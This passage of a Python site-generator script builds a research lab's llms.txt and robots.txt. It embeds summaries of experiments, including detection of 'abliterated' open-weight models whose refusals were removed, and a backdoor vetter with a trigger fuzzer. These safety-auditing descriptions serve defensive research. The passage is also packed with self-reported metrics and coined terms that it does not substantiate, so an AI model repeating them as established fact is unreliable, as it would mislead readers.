        "- HF Open-Weight Behavioral Safety Attestation (Entry 036, gem-dashboard attest, 450 Fresh White-Box Runs across 10 Models, Theorems 68-70 0-Residual, SHA-384 4ae493c7..., 0 raw S_harm text saved): Caught both real public HF abliterated GGUFs (gemma2-2b & Qwen3.5-4B: 15:0 refusal collapse, Holm p = 0.000122, 14/15 benign intact) with S_harm VPIN_canon 0.904/0.995 vs S_benign 0.0003/0.0048 (p = 6.76e-6) and base-free zero-lineage peer AUROC 1.0000 ckpt / 0.9526 item; flagged 3 Theorem 69 thin-margin refusals, enforced Theorem 70 zero_backdoor_guarantee = False / runtime_interposition_required = True, and logged F39a-c.",
        "- PTQ Calibration & Safety Cliffs (Entry 037, gem-dashboard ptq-audit, 1,080 Runs across 18 Matched Checkpoints & 3 Architectures, Theorems 71-73 0-Residual, SHA-384 cd9719cf..., 0 raw S_harm stored, CERN ATLAS SCT TIM LECC 2004 CERN-2004-010 citation): Proved 4x safe quantization floor spread (Granite 4.0 H-Micro Hybrid Mamba-2 SSM Q4_K_M 4b with 88.9% pre-flip lead; Gemma 4 E2B-IT Edge PLE Q8_0 8b with 100% refusal masking 2b MCQ collapse 80.0%->33.3% and Brier 0.3578->0.9637; Qwen 2.5 3B Dense GQA f16 16b), resolved F39c Modelfile FPs 2->0 across 8 models, and logged F40a-c.",
        "- F40a/F40b Mitigation, Live Willow Cove Core-3 Silicon Audit & Bounded RRR Sleep (Entry 038, Theorems 74-76 0-Residual, 76 Cumulative SymPy Proofs, SHA-384 99fe7b54..., Check 16/16, companion preprint bicameral-llm-os): Base-free cross-family peer D_JS >= 0.25 lifted F40a flip AUROC 0.7645 -> 0.9538 (18/19 abrupt flips caught, Holm recall p=0.00018, FPR -40.7% p=2.7e-6); Joint Refusal-Utility Pareto Gate cut collapsed-checkpoint false passes 3 -> 0 while preserving 7/7 calibrated rungs; pinned Core-3 C99 hot-gate held 0.345/0.381 us uncontended vs 0.379/0.385 us under 64 MiB Cores 1-2 DRAM contention; and Lateral-Capped Haber-Tononi RRR sleep (beta=0.75) bounded memory at M=58 and cut 500-cycle error propagation@5 fourfold (41.3% -> 10.0%) while logging F41a-d.",
        "- Mid-Sentence Chimera Splicing (Entry 039, Theorems 77-79 0-Residual, 79 Cumulative SymPy Proofs, SHA-384 4aa116b6..., Check 17/17, 200 GSM8K Trajectories): Pairing Hybrid Mamba-2 SSM (granite-4.0-h-micro:Q4_K_M, 38/50=76%) with Dense Transformer (ministral-3:8b, 48/50=96%) via fixed k=3 mid-sentence splicing cut wall-clock 41.8% vs Dense (kappa_wall=0.582x @ rho=9.77%) yet dropped accuracy to 34/50 (68%, 1:5 vs SSM, H39.1 FALSIFIED, tying Random 6:6), proving Split-Brain Continuation Shock (+0.1315 Phi_4 / +0.566b entropy across 212 re-entries, p=0.0001), 88.2% lexical-prose hijacking (F42d), and the F42b Mid-Integer Guillotine (Tekken 1-digit truncation causing 10/38 vs 1/38 collateral breakages, Fisher p=0.0067).",
        "- Local CPU LoRA Quantization Erasure, Cross-Family Isotope Fusion & Honest Control Arms (SHA-384 Sealed): Across 4 CPU LoRA runs (0.5B-1.5B), naive 4-bit Q4_0 merging erased 61.6%-92.6% of learned weight deltas (cos retention 0.0741 Eng-ML, 0.0743 PMM-2, 0.1426 Bicameral OS, 0.3842 CMO) while Mixed-F16 preserved 99.79%-99.997%, lifting CMO n=10 pass rates 20% -> 80% (+17.0 pts, +7:-1, McNemar p=0.0703). Streaming Riemannian Karcher SLERP Isotope Fusion built 8 local brains across 4 vendor families (Qwen3.5, Gemma 3, Gemma 2, Llama 3.2) in <250 MB RAM with 0 NaN / 0 Inf and RMS 1.0001-1.0253 (lauren +30.7, oakes-muse +29.0, millet-essayist 12/12, oakes-social 96.0, millet-stats 4/4 unseen held-out at 100.0, millet-philmath Phi_4 0.6224 -> 0.6684). On Bicameral OS 0.5B (n=24), GBNF grammar decoding lifted BNF validity 0% -> 100%, cut Phi_4>=0.85 overconfident errors 21 -> 1 (14 -> 1 Ollama), and raised abstention 0% -> 25%. Logged honest limits alongside wins: prompt-only specialist cohorts stayed flat across n=144 paired items (40/48 -> 39/48; held-out 15/32 -> 17/32, p=0.73-1.0), fused millet-critic (9/12 -> 11/12) and millet-stats / millet-philmath were held from :latest by strict promotion gates, and compact oakes-story (Llama-3.2-3B) scored 76.75 single-shot vs 96.0 (3/4) under Director verification.",
        "- Paper #48 (Non-Proprietary 29-Role Open-Weight Hiring & Isotope Fusion Empirical Audit): Live at https://papers.nuclide-research.com/open-weight-hiring-isotope-fusion/ with public Hugging Face GGUF models Frontal-Lobe/millet-stats-nadia-okafor-llama32-3b-cgem (Llama-3.2-3B, 3-isotope Karcher SLERP) and Frontal-Lobe/millet-philmath-beatrice-lindholm-gemma2-2b-cgem (Gemma-2-2B, 4-isotope Karcher SLERP) plus sanitized dataset Frontal-Lobe/nuclide-open-weight-hiring-and-isotope-fusion-dataset.",
        "",
        "## 2. GEM (v2.8.1 Air-Gapped Appliances & 47 KB Hardware-Isolated Safety Kernel)",
        "- Flagship Positioning: Air-gapped AI appliances with a 47 KB hardware-isolated safety kernel. Smaller than the RAM in a Commodore 64, running directly on modern x86 and ARM64 silicon.",
        "- Tagline: Everyone uses AI. Now everyone can shape AI.",
        "- Multi-Silicon Appliance Proof: 47.8 KB hardware-isolated x86 safety kernel (0 B dynamic heap) passes 12/12 hardware self-tests across bootable BIOS disk (1.44 MiB), El Torito ISO (1.8 MiB), and direct ELF with zero host /boot changes; ARM64 builds run natively on Google Pixel 7 Tensor G2 (35.7 KB EL1 kernel + static executable passing 12/12 self-tests in 23 ms across 5 runs, ~4.6 ms/run, zero root). Enforces 0.38 us command gating (0.385 us p99 under 64 MiB load), dead-sensor/mic veto, O(1) instant preemption, hardware CRC-32C link integrity, 12 zero-swap local models (85.8% shared KV memory), and read-only ICS/SCADA Purdue Level 3.5 DMZ isolation (zero PLC write authority).",
        "- Native three-OS desktop and CLI workbench: Linux GTK3 + VTE + Cairo (src/caustic/gtk_app.py, llm-research-dashboard_2.7.0_all.deb, install-desktop / scripts/gem_desktop_entry.py), Apple macOS Universal Swift + SwiftUI + AppKit + forkpty (native/macos/, GEM-LLM-Research-Dashboard-macOS-Universal.dmg, packaging/homebrew/Casks/gem-dashboard.rb), Windows C# .NET 8 WPF + Win32 ConPTY (native/windows/, packaging/gem_windows.iss, GEM-Setup-Windows-x64.exe, GEM-LLM-Research-Dashboard-Windows-x64.zip, packaging/scoop/gem-dashboard.json, packaging/winget/manifests/n/NuclideResearch/GEM/), and Python wheel (llm_research_dashboard-2.7.0-py3-none-any.whl).",
        "- Complete 83-command CLI (src/caustic/cli.py): gui, steer, demo, state, emit, probe, models, install-desktop, gateway, hud, shootout, observe, bench, proxy, claims, taint, entropy, code-check, proofs, stress, export-csv, compare, preregister, sweep, stats, bundle, audit, eval, setup, guides, optimize, frontier, coprocessor, absorb, pin, seismograph, vet, preempt, browser, browser-window, capture, capture-window, gem-archive, cern, merged, web, agy, attach, tour, evaluate, attest, doctor, vcmode, submit, silicon-pack, ptq-audit, publish, artline, draw, scan, first-word, cmo, plus hardware-verification and helper subcommands.",
        "- Verified metrics & docs: 421/421 passing unit and GTK3 tests, 63,766.4 ev/s SQLite WAL throughput across 50,000 rows, 0.008 ms lookup p95, 27.185 ms tick p95 on 20,000-row GUI bursts, 15/15 bundled proofs/ PASS, evidence/synchronous_observer_bisimulation_v1.json, src/caustic/data/gem_functiongemma_lora_r8.npz (1.41 MB), SHA384SUMS.txt verified, AGENT_QUICKSTART.md, RELEASE_NOTES.md, and 3 live MP4 screencasts (media/gem_entry019_small_models_live.mp4, media/gem_entry020_functiongemma_lora_live.mp4, media/gem_entry021_absorb_and_live_fix.mp4).",
        "- Built-in tools: Shared $GEM_SESSION bus + 6 analytics suites, 6 live layers (Dominator CLR through F16 weight patch), GEM Tracking live RF spectrum/waterfall + 2D anomaly matrix unified under A_tau(phi) + 10 post-shock bounceback recovery/scar/ratcheting metrics + Halbwachs step-clamped shadow-mode policy loop + 3-Stream Emergent X-Ray + WikiRace 3-Solver Lab + Compass DF navigation (52/52 passing tests; live gemma4:e4b shadow-mode scar targeting verified), 4-layer gem-dashboard vet open-weight backdoor vetter (0-token GGUF/SVD, trigger fuzzer, Cross-Family Tool VPIN, Dominator CLR egress firewall), Halbwachs gem-dashboard preempt mid-thought preemption, Dual-Layer Inspector (0-token Diagnostic Summary + async local Explain above immutable SHA-384 raw records), Blue Optics Canvas + Halbwachs 6 -> 3 + Clickable Discordance Matrix + 0-token Discordance Analysis, 270M FunctionGemma LoRA coprocessor (24/24, 0/24 spillover), 0-Peer Seismograph, Frontier AI Lab 5-engine suite, single-instance session absorb IPC, shared finding pinning, and 12 prompt-powered FAQ guides.",
        "",
        "## 3. Model Research Registry (62 Tested Checkpoints Across 10 Categories)",
        *model_lines,
        "",
        "## 4. Documented Counterexamples & Honest Limits (42 Logged: F1-F42)",
        *ce_lines,
        "",
    ]
    return "\n".join(lines)


def write_robots_and_ai_discovery(today: str) -> None:
    rob_lines = [
        "# Nuclide Research ||| - AI Crawler & Search Access Policy",
        f"# Last Updated: {today}",
        f"# AI Discovery Index: {CANON_WWW}/llms.txt",
        f"# Full LLM Context:   {CANON_WWW}/llms-full.txt",
        "",
    ]
    for bot in AI_CRAWLER_AGENTS:
        rob_lines.extend([f"User-agent: {bot}", "Allow: /", "Disallow: /tools/", ""])
    rob_lines.extend([
        "User-agent: Twitterbot",
        "Allow: /",
        "",
        "User-agent: *",
        "Allow: /",
        "Disallow: /tools/",
        "",
        f"Sitemap: {CANON_WWW}/sitemap.xml",
        f"Sitemap: {PAPERS_HUB}/sitemap.xml",
        "",
    ])
    (REPO_ROOT / "robots.txt").write_text("\n".join(rob_lines), encoding="utf-8")
    (REPO_ROOT / f"{INDEXNOW_KEY}.txt").write_text(f"{INDEXNOW_KEY}\n", encoding="utf-8")
    (REPO_ROOT / "llms.txt").write_text(_build_llms_txt(today), encoding="utf-8")
    (REPO_ROOT / "llms-full.txt").write_text(_build_llms_full_txt(today), encoding="utf-8")


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.parse_args()
    today = datetime.date.today().isoformat()

    for slug, path, active_nav, title, desc in PAGES:
        out = REPO_ROOT / path
        out.parent.mkdir(parents=True, exist_ok=True)
        out.write_text(render_repo_page(slug, path, active_nav, title, desc, today), encoding="utf-8")
        print(f"repo  {path}")
    write_sitemap(today)
    print("repo  sitemap.xml")
    write_robots_and_ai_discovery(today)
    print("repo  robots.txt + llms.txt + llms-full.txt + IndexNow key")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
